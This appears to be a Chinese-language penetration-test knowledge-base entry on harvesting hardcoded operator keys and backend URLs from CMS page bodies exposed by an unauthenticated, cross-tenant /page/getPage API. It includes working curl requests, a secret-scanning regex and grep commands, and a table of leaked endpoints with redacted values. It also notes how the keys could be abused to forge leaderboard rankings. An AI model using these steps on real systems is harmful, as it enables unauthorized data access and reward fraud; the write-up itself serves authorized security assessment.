# CMS 页面正文里挖运营侧硬编码密钥

> 本条是 kb#27463 §2 尾「3.93MB 全量扫 api_key|apikey|accessId|accessToken|secret|password 无明文」的**反例与更正**。
> 漏报原因不是没密钥，而是**命名集合不对**：运营工具页里的密钥叫 `WORKER_KEY` / `DOWNLINE_WORKER_KEY`，后端地址叫 `API_URL` / `*_API_URL`，主机是 `*.workers.dev`。

## 0. 适用面

- 目标为 **module 参数路由的 PHP 网关**：`POST /api/v1/index.php`，`application/x-www-form-urlencoded`，响应统一包裹 `{"status":"SUCCESS|ERROR","data":...,"timestamp":"...","runTime":N}`。
- CMS 的 page 模块把页面正文（`html` + `css`）**原样**存库、原样下发，运营人员往里贴的整段 `<script>` 也在内 —— 这是密钥进入 CMS 的通道。
- 读取面零凭据（详见 kb#27331）：换 `merchantId` 即换租户，带 `pageId` 即定向单页。
- **必须 `curl --noproxy '*'` 直连**：该类目标经代理会 TLS 中断或改写响应，是本类假阴性第一来源。
- 串行 ≥2s，**全程只读**。扫出来的第三方域一律先放一边，域外不探测。

## 1. 单页定向复现（1 发）

```bash
H=<TARGET_HOST>            # 目标域名
IP=<ORIGIN_IP>             # 源站 IP
MID=<MERCHANT_ID>          # 目标 merchantId
PID=<PAGE_ID>              # 目标 pageId
curl -sk -m 40 --noproxy '*' --resolve "$H:443:$IP" \
  -X POST "https://$H/api/v1/index.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "module=/page/getPage&merchantId=$MID&pageId=$PID" \
  -o p.json -w '[http=%{http_code} bytes=%{size_download} t=%{time_total}]\n'
```

命中判据（三条同时成立）：

1. `200` + `status=SUCCESS` + `data` 为 `list[1]`，元素 `id` 与传入 `pageId` 一致（证明参数被真实解析）；
2. `data[0].html` 是完整正文（数千至数万字节），含 `<script>` 内联块；
3. `html` 内出现形如 `const <NAME> = "<value>"` 的赋值，且 `<NAME>` 里带 `KEY`/`URL`/`TOKEN`/`SECRET`。

本实例实测（2026-11-11，零凭据）：

```
POST /api/v1/index.php   module=/page/getPage&merchantId=10511&pageId=15171
→ 200 / 22067B / status=SUCCESS / data=list[1]
  data[0].pageUrl = "monthly-top10-deposit"
  data[0].html    = 10806B
```

正文逐字命中：

```js
const API_URL    = "https://top-deposit-gateway.<sub>.workers.dev/api/monthly";
const WORKER_KEY = "<REDACTED>";            // 22 字符，形如 <brand>-worker-<年份>
const REFRESH_MS = 60000;
...
const url = `${API_URL}?year=${encodeURIComponent(year)}&month=${encodeURIComponent(month)}`;
const r = await fetch(url, { headers: { "x-worker-key": WORKER_KEY } });
```

**为什么判定是可用密钥而不是装饰**：同一个页面里该变量被作为**唯一鉴权头** `x-worker-key` 送进上游 `fetch`，没有其它凭据、没有签名、没有 cookie。页面可见 ⇒ 密钥可用（持有者可直接绕过前端打该网关）。

## 2. 关键复用点：批量提取要扫「业务化命名」

### 2.1 一次拉全租户页面

```bash
curl -sk -m 60 --noproxy '*' --resolve "$H:443:$IP" \
  -X POST "https://$H/api/v1/index.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "module=/page/getPage&merchantId=$MID" -o all_$MID.json
```

判据：`200` + `SUCCESS` + `data[]` 多元素；每个元素含 `id/pageUrl/pageTitle/html/css`。
（租户有无页面的三态：有页 → 大响应；租户存在无页 → `83B data=[]`；租户不存在 → `110B {"message":"Invalid Merchant."}`）

### 2.2 逐页扫 html —— 正则必须覆盖的业务化命名

```python
import json, re, sys, html as htmllib
d = json.load(open(sys.argv[1]))
# 只匹配「const/let/var NAME = "字面量"」，NAME 里含 KEY/URL/TOKEN/SECRET
pat = re.compile(r'(?:const|let|var)\s+([A-Za-z0-9_]*(?:KEY|URL|TOKEN|SECRET)[A-Za-z0-9_]*)\s*=\s*"([^"]{4,300})"')
for pg in (d.get('data') or []):
    h = htmllib.unescape(pg.get('html') or '')
    for name, val in pat.findall(h):
        print(f"{pg.get('id')}\t{pg.get('pageUrl')}\t{name}\t{val}")
```

**必须再补三类「值侧」特征**（命名可能不含关键词）：

```bash
# 3) 主机侧：Cloudflare Workers / 反代后端 / 非主站域
grep -oE 'https://[a-z0-9.-]+\.workers\.dev[^"'"'"' ]*' page.html
grep -oE 'https://[a-z0-9.-]+/(api|pay|v1)/[^"'"'"' ]*' page.html
# 4) 请求头侧：自定义鉴权头
grep -oE 'headers\s*:\s*\{[^}]{0,200}\}' page.html
# 5) 使用点确认：变量是否真的进了 fetch/axios/XMLHttpRequest
grep -nE 'fetch\(|axios\.|XMLHttpRequest' page.html
```

判据：某 `NAME = "value"` 同时满足 —— ① 值不是占位符（非 `YOUR_KEY` / `xxx` / `__XXX__` / 空串）；② `NAME` 在同一页的 `fetch`/请求头里被引用；③ 值长度与熵像真实密钥（本例 22 / 40 字符）。

### 2.3 本批实测命中的完整清单（值为脱敏占位）

| merchantId | pageId | pageUrl | 变量 | 值形态（脱敏） | 用途 |
|---|---|---|---|---|---|
| 10511 | 15171 | monthly-top10-deposit | `API_URL` | `https://top-deposit-gateway.<sub>.workers.dev/api/monthly` | 入金排行榜读接口 |
| 10511 | 15171 | 同上 | `WORKER_KEY` | `<REDACTED>`（`<brand>-worker-<4位年份>`，22 字符） | 请求头 `x-worker-key` |
| 10511 | 19755 | monthly-top10-downline | `DOWNLINE_API_URL` | `https://its2-downline-api.<sub>.workers.dev/api/downline` | 下线榜读接口 |
| 10511 | 19755 | 同上 | `DOWNLINE_WORKER_KEY` | `<REDACTED>`（大写+下划线+年份+`SECURE`+4 位数字，40 字符） | 请求头 `x-worker-key` |
| 10511 | 27702 | test | `API_URL` | `https://<internal-api-host>/api/v1/index.php` | 内部后端 |
| 50356 | 23769 | ref-ranking | `API_URL` | `https://<other-brand>.as6868.com/api/v1/index.php` | 内部后端 |
| 10139 | 27482 | withdraw-ranking | `API_URL` | `https://ranking.<vendor>.com/top-withdrawal-customers?company=<brand>` | 提现榜（第三方，域外） |

> 注意 `pageTitle` 为空的页面同样可能是运营工具页（本实例 15171/19755 的 `pageTitle` 皆为空串），**不要用 pageTitle 过滤**。

## 3. 判据汇总

1. `module=/page/getPage&merchantId=<MID>&pageId=<PID>` → `200` + `SUCCESS` + `list[1]` + id 回显一致。
2. `data[0].html` 含内联 `<script>`，并命中 `(const|let|var) <*KEY|URL|TOKEN|SECRET*> = "..."`。
3. 该变量在同页的 `fetch(...)` URL 或 `headers` 中被真实引用（不是注释、不是死代码）。
4. 值为非占位符真实串（长度/熵合理）。
5. 反证基线：同一接口打一个不存在的 `pageId` → `200 / 83B / data=[]`（证明不是万能兜底返回）。

## 4. 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| 扫 `api_key\|apikey\|secret\|password\|accessToken` 全阴性 | **命名不匹配**，本条就是为了修这个。改扫 `KEY\|URL\|TOKEN\|SECRET` 全命名的 const/let/var 赋值 + `workers.dev` 值侧特征 |
| 只取 `data[0]` 或按 `pageTitle` 过滤 | 漏页。必须遍历 `data[]` 每页 `html`；运营工具页 `pageTitle` 常为空 |
| 000 / TLS EOF / 超时 / 返回 SPA 壳 | 走了代理。必须 `--noproxy '*'`；必要时 `--resolve <host>:443:<origin_ip>` 锁源站 |
| `108B {"message":"Invalid Action!"}` | module 未注册 / 前缀或大小写不对 |
| `110B {"message":"Invalid Merchant."}` | merchantId 不存在（或该实现要求先有有效会话） |
| `83B data=[]` | 租户存在但无页面，或 pageId 不属于该租户（跨租户交叉查询必然为空，见 kb#27331 §4） |
| 页面里有 `const WORKER_KEY = "..."` 但请求头对不上 | 该页是旧版残留稿，密钥可能已轮换；以「使用点一致」为准，别只看声明 |
| html 里的 `<script>` 被 HTML 实体化（`&lt;script&gt;`） | 先 `html.unescape()` 再扫 |

## 5. 影响与定级

**medium**。理由与边界：

- 该密钥是运营侧排行榜/下线榜网关的**共享密钥**，与网关地址同页硬编码；而页面本身经免鉴权 `/page/getPage` 对全网可读（`merchantId` 可枚举），**密钥事实上等于公开**。
- 持有者可绕过前端直连 `*.workers.dev` 网关读写榜单数据，可能被用于伪造充值/提现排行榜名次以骗取排行榜奖励（排行榜奖励属于其运营激励的一环），并顺带暴露内部后端拓扑（多个内部 API 域）。
- **不提升为 high 的理由**：密钥作用域仅限排行榜类读接口，未证实可触达资金 / 订单 / 会话；且未做任何域外验证。
- **绝不能把「拿到 key」等同于「能改余额」**：排行榜网关与资金链路是否同源，材料中无任何证据。主线（伪造入金 → 余额增加 → 可提现）仍需回到充值建单 / 支付回调 / 入金审核面。

## 6. 证伪条件

- `pageId` 定向返回 `108B Invalid Access!` / `Invalid Action!` / 空体 → 该页并非匿名可读，本结论不成立。
- `html` 中不存在 `*_KEY` / `*_API_URL` 字面量，或值仅为 `YOUR_KEY`、`__PLACEHOLDER__` 一类占位符 → 不成立。
- 变量虽有声明但全页无任何 `fetch`/`headers` 引用 → 只是注释或死代码，不构成可用凭据泄露。
- 用该密钥打网关返回 `401/403` → 密钥已轮换或失效，只能报「历史泄露」，定级下调。

## 7. 未闭环 / 域外（后续别踩线）

1. 扫出的 `*.workers.dev`、`intensity2aus.net`、`kingpokie8.as6868.com` 等均在**授权范围外**：本条与来源轮次均未向其发送任何请求。要验证密钥权限粒度（只读榜单 vs 可写）**必须先扩授权**。
2. 同批页面里另有 `/vip/claimReward` 直接 `fetch https://vipprogram.*.workers.dev`，请求体只用 `accessid + player_id`（无 accessToken）的「单因子领奖」契约，同样域外，未测。
3. 若目标环境用代理池，注意本类目标代理整体不可用（`TLSV1_ALERT_INTERNAL_ERROR`），唯一稳定通道是 `curl -sk --noproxy '*' --resolve`。

## 8. 与已有条目的关系

- **kb#27331**：讲「怎么用 `/page/getPage` 零鉴权跨租户读页面」，是**读取面**；本条是它读出来的内容里**怎么挖密钥**，是下游提取方法 + 具体泄露物清单，互补不重复。
- **kb#27463**：讲同读取面的**利用上限**，其中「扫 api_key/secret/password 无明文」一条**被本条更正**——不是没有凭据，是命名集合没覆盖 `WORKER_KEY` / `*_API_URL`。后续再跑该类扫描时请直接用本条的命名集合。